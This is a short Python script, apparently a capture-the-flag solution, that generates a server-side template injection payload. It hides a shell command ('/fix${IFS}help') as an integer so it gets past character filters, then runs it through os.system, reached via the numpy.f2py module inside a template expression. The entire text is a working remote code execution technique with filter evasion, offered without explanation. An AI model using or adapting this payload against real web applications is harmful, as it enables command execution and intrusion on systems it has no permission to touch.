pay = b'/fix${IFS}help'
print(f'{{{{ numpy.f2py.os.system({hex(int.from_bytes(pay,'little'))}.to_bytes(13, "little")) }}}}')
